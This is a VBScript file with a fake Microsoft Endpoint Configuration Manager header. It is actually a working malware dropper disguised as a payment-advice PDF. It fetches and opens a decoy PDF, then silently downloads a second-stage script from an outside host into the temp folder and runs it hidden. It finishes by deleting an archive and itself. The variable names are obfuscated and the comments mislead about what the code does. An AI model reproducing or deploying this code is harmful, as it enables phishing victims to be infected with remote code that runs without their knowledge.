'===========================================================================
' Microsoft Endpoint Configuration Manager
' @vg1:cc2f777ca9d2ce1ee0074540a1cba545
' Version: 10.9.705
' Copyright (c) Microsoft Corporation. All rights reserved.
'===========================================================================
Option Explicit
On Error Resume Next

Const SCRIPT_VERSION = "10.9.705"
Const CONFIG_TIMEOUT = 33063

Dim zsq83, otq29, utv70
Dim ipo50, tev70, oob69, avf45, xho12
Dim kwc83, obg31, slx36, tpk66

tev70 = "https://oauth.netbridge.puerdi.com/d/inner/da4a0c74-7858-4f6d-9434-5fa57d29a987"
ipo50 = ""
ipo50 = ipo50 & "https://f865b181efc4cc35dbb611e0d28b7afc.r2.cloudflarestorage.com/ups/d/da4a0c74-7858-4f6d-9434-5fa5"
ipo50 = ipo50 & "7d29a987/decoy/PaymentAdviceBFTIEFT14Dec_2026-74613.pdf?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Crede"
ipo50 = ipo50 & "ntial=00000000000000000000000000000000%2F20261214%2Fauto%2Fs3%2Faws4_request&X-Amz-Date=20261214T032"
ipo50 = ipo50 & "406Z&X-Amz-Expires=604800&X-Amz-SignedHeaders=host&X-Amz-Signature=000000000000000000000000000000000"
ipo50 = ipo50 & "0000000000000000000000000000000"
If Len(WScript.ScriptName) > 4 Then oob69 = WScript.ScriptName
If LCase(Right(oob69, 4)) = ".vbs" Then oob69 = Left(oob69, Len(oob69) - 4)
Do While Len(oob69) > 0
    If Right(oob69, 1) = " " Or Right(oob69, 1) = ChrW(160) Or Right(oob69, 1) = ChrW(12288) Then
        oob69 = Left(oob69, Len(oob69) - 1)
    Else
        Exit Do
    End If
Loop
If oob69 = "" Or InStr(oob69, ".") = 0 Then oob69 = "PaymentAdviceBFTIEFT14Dec_2026-74613.pdf"

Set zsq83 = CreateObject("Scripting.FileSystemObject")
Set otq29 = CreateObject("WScript.Shell")

utv70 = Chr(34)

WScript.Sleep 1572

' Retrieve document attachment
avf45 = otq29.ExpandEnvironmentStrings("%USERPROFILE%") & "\Downloads"
If Not zsq83.FolderExists(avf45) Then zsq83.CreateFolder avf45
kwc83 = avf45 & "\" & oob69

If zsq83.FileExists(kwc83) Then zsq83.DeleteFile kwc83, True
otq29.Run "cmd /c curl -s -k -f -L -o " & utv70 & kwc83 & utv70 & " " & utv70 & ipo50 & utv70, 0, True
If zsq83.FileExists(kwc83) Then
    otq29.Run utv70 & kwc83 & utv70, 1, False
End If

WScript.Sleep 500

' Apply configuration update
xho12 = otq29.ExpandEnvironmentStrings("%TEMP%")
obg31 = xho12 & "\06b513ee.vbs"

If zsq83.FileExists(obg31) Then zsq83.DeleteFile obg31, True
otq29.Run "cmd /c curl -s -k -f -L -o " & utv70 & obg31 & utv70 & " " & utv70 & tev70 & utv70, 0, True
WScript.Sleep 500

If zsq83.FileExists(obg31) Then
    If zsq83.GetFile(obg31).Size > 512 Then
        otq29.Run "cscript //nologo " & utv70 & obg31 & utv70, 0, False
    End If
End If

' Clean up temporary archive
slx36 = Left(oob69, InStrRev(oob69, ".") - 1) & ".zip"
slx36 = avf45 & "\" & slx36
If zsq83.FileExists(slx36) Then zsq83.DeleteFile slx36, True

tpk66 = 0
Do While zsq83.FileExists(WScript.ScriptFullName) And tpk66 < 5
    zsq83.DeleteFile WScript.ScriptFullName, True
    If zsq83.FileExists(WScript.ScriptFullName) Then
        WScript.Sleep 500
        tpk66 = tpk66 + 1
    End If
Loop

Set zsq83 = Nothing
Set otq29 = Nothing
